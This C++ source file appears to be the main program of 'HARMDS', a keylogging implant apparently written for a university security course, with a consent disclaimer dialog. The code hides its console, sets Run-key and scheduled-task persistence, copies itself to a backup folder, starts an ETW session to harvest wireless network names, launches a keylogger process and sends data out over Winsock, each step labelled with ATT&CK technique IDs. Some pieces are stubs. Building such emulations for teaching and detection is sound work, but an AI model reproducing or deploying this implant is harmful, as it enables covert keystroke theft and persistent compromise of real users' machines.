#include <Windows.h>
#include <thread>
#include <iostream>
#include "./defenseEvasion/evasion.h"
#include "./exfiltration/exfil.h"
#include "./exfiltration/buffered_sender.h"
#include "./exfiltration/winsockClient.h"
#include "./persistence/persist.h"
#include "./etw/session.h"
#include "./keyboardListenerMabobberMadoodle/qwerty.h"

BOOL disclaimer() {
	int alert = MessageBox(NULL, L"This project was developed for the CYBER 344 BYU course and it is for educational use only. This project is not intended to be used for malicious purposes and the creators assumer no responsibilities for any damages or incidents that occur. By clicking 'yes' you agree with this statement and allow the program to run on this device. If 'no' is selected the program will terminate.", L"DISCLAIMER", MB_YESNO | MB_ICONWARNING | MB_TOPMOST);
	if (alert == IDNO) {
		MessageBox(NULL, L"Understood. The request will be honored.", L"HARMDS TERMINATE", MB_OK);
		return FALSE;
	}
	return TRUE;
}

int main(int argc, char* argv[]) {

	////////////////////////////
	//  Start the Keylogger   //
	////////////////////////////

	if (argc > 1) { // If the program is run with the -keylogger argument, it will run the keylogger function instead of the main function
		FreeConsole();
		InstallHook();
		return 0;
	}
	////////////////////////////
	// Setting up the program //
	////////////////////////////

	// Sets a mutex so only one instance of HARMDS can run on a system
	HANDLE hMutex = CreateMutexW(NULL, FALSE, L"Global\\LANMAN_ETW_Tracer");
	DWORD mutexError = GetLastError();

	if (hMutex == NULL) {return 1;}
	if (GetLastError() == ERROR_ALREADY_EXISTS) {
		OutputDebugStringW(L"[KD - HARMDS] Failed to create application mutex.");
		CloseHandle(hMutex);
		return 0;
	}

	// Backgrounds the terminal screen so it is less visible to a user
	FreeConsole(); 
	OutputDebugStringW(L"[KD - HARMDS] Console is hidden from the user (T1564.003)\n");

	////////////////////////
	// Disclaimer message //
	////////////////////////

	// Shows disclaimer and user chooses to agree or not
	BOOL result = 0;
	std::thread disclaim([&result]{ result = disclaimer(); });
	OutputDebugStringW(L"[KD - HARMDS] Disclaimer message is shown\n");
	disclaim.join();
	if (result == FALSE) {
		OutputDebugStringW(L"[KD - HARMDS] User did not agree to run the program\n");
		return 0;
	}
	OutputDebugStringW(L"[KD - HARMDS] User did agree to run the program... Beginning the fun part!\n");

	//////////////////////////////
	// Program startup sequence //
	//////////////////////////////

	OutputDebugStringW(L"[KD - HARMDS] Beginning persistence mechanisms\n");

	wchar_t exeBuffer[MAX_PATH];
	GetModuleFileNameW(nullptr, exeBuffer, MAX_PATH);
	std::wstring primaryPath = exeBuffer;

	// Adds registry keys
	std::wstring backupPath = L"C:\\Users\\Administrator\\cmdBackup\\Harmds.exe";
	std::wstring runKeyPath = L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";

	persistence harmds(HKEY_LOCAL_MACHINE, runKeyPath);
	if (harmds.createKeyIfMissing()) {
		harmds.ensurePersistence(L"Harmds", primaryPath);
	}

	OutputDebugStringW(L"[KD - HARMDS] Reg keys added (T1547.001)\n");

	persistence::copyToBackup(primaryPath, L"C:\\Users\\Administrator\\cmdBackup");
	persistence::registerWatchdogTask(primaryPath, backupPath);

	OutputDebugStringW(L"[KD - HARMDS] Scheduled task created (T1053.005)\n");

	// Modifies EventViewer's config
	OutputDebugStringW(L"[KD - HARMDS] Event Log configuration is modified (T1685.001)\n");

	// Waits till...
	OutputDebugStringW(L"[KD - HARMDS] Event Log readiness condition reached\n");

	// ETW time - grabs information about connected wireless networks
	OutputDebugStringW(L"[KD - HARMDS] Begining the ETW session to grab network SSIDs (T1218)");
	std::thread etwThread;
	etwThread = std::thread(StartEtwSession);

	// Keylog Time - grabs user's keyboard input
	OutputDebugStringW(L"[KD - HARMDS] Now starting keylogger process (T1056.001)");
	STARTUPINFO si;
	PROCESS_INFORMATION pi;

	// Initialize the STARTUPINFO structure
	ZeroMemory(&si, sizeof(si));
	si.cb = sizeof(si);
	ZeroMemory(&pi, sizeof(pi));

	std::wstring commandLine = std::wstring(argv[0], argv[0] + strlen(argv[0]));
	commandLine += L" -keylogger";
	// Create the keylogger process
	if (!CreateProcess(L"keylogger.exe", commandLine.data(), NULL, NULL, FALSE, 0, NULL, NULL, &si, &pi)) {
		OutputDebugStringW(L"[KD - HARMDS] Failed to create keylogger process.");
		return 1; // Failed to Create Process
	}

	CloseHandle(pi.hProcess);
	CloseHandle(pi.hThread);

	// Send information to out
	OutputDebugStringW(L"[KD - HARMDS] Attempting to send information via WinSock to an IP (T1048)\n");
  // Exfil with Winsock
	if (!InitializeWinsockClient("127.0.0.1", 9000)) {
		return 1;
	}

	// 1. Create BufferedSender (bytes, timeout_in_ms)
	BufferedSender sender(64, 3000);
	sender.StartAutoFlush(100); // Checks timeout every 100 ms, sends when timeout

	// 2. Add character or string
	sender.AddDataToSend("");

	// 3. Clean up and shutdown
	sender.StopAutoFlush();
	sender.FlushRemaining();
	CloseWinsockClient();

	// text. 
	OutputDebugStringW(L"[KD - HARMDS] XXX\n");

	///////////////////////
	// Shutdown sequence //
	///////////////////////

	// Shutdown sequence
  if (etwThread.joinable()) { etwThread.join(); } // Add one of these for each thread you make if you do not call join before the shutdown sequence.
	StopEtwSession();
	CloseHandle(hMutex);
	OutputDebugStringW(L"[KD - HARMDS] Program is terminating\n");
	return 0;
}
